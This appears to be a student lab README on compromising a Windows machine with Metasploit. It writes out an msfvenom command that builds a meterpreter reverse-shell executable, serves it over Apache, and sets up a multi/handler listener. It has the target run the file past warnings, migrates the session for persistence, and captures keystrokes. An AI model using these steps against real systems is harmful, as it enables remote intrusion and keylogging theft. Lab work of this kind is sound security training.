# Compromising-windows-using-Metasploit
Compromising windows using Metasploit
# Metasploit
Compromising windows using Metasploit

# AIM:

To Compromise windows using Metasploit .

## DESIGN STEPS:

### Step 1:

Install kali linux either in partition or virtual box or in live mode

### Step 2:

Investigate on the various categories of tools as follows:

### Step 3:

Open terminal and try execute some kali linux commands

## EXECUTION STEPS AND ITS OUTPUT:

Find the attackers ip address using ifconfig
## OUTPUT:

![Alt text](img/01-ifconfig.png)
## STARTING METASPLOIT


![Alt text](img/5-ifconfig.png)

msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.2 -f exe > fun.exe
## OUTPUT:
![Alt text](img/6-ifconfig.png)

copy the fun.exe into the apache /var/www/html folder
## OUTPUT:
![Alt text](img/7-ifconfig.png)

Start apache server
sudo systemctl apache2 start
## OUTPUT:
![Alt text](img/4-ifconfig.png)

Check the status of apache2
## OUTPUT:

![Alt text](img/8-ifconfig.png)

Invoke msfconsole:
## OUTPUT:

![Alt text](img/9-ifconfig.png)
Type help or a question mark "?" to see the list of all available commands you can use inside msfconsole.
## OUTPUT:


![Alt text](img/10.png)
Starting a command and control Server
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0

## OUTPUT:
![Alt text](img/11.png)



On the target Windows machine, open a Web browser and open this URL, replacing the IP address with the IP address of your Kali machine:
http://192.168.1.2/fun.exe  ( Replace IP address appropriately)
The file "fun.exe" downloads. 
## OUTPUT:



Bypass any warning boxes, double-click the file, and allow it to run.
## OUTPUT:



On kali/parrot give the command exploit
## OUTPUT:



To see a list of processes, at the meterpreter > prompt, execute this command:
ps  ⇒ can see the fun.exe process running with pid 1156
## OUTPUT:



The Metasploit shell is running inside the "fun.exe" process. If the user closes that process, or logs off, the connection will be lost.
To become more persistent, we'll migrate to a process that will last longer.
Let's migrate to the winlogon process.
At the meterpreter > prompt, execute this command:

migrate -N explorer.exe
## OUTPUT:


at meterpreter > prompt, execute this command:
netstat
A list of network connections appears, including one to a remote port of 4444, as highlighted in the image below.
Notice the "PID/Program name" value for this connection, which is redacted 
## OUTPUT:



Post Exploitation
The target is now owned. Following are meterpreter commands for key capturing in the target machine
keyscan_start	Begins capturing keys typed in the target. On the Windows target, open Notepad and type in some text, such as your name.
## OUTPUT:




keyscan_dump	Shows the keystrokes captured so far
## OUTPUT:


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.
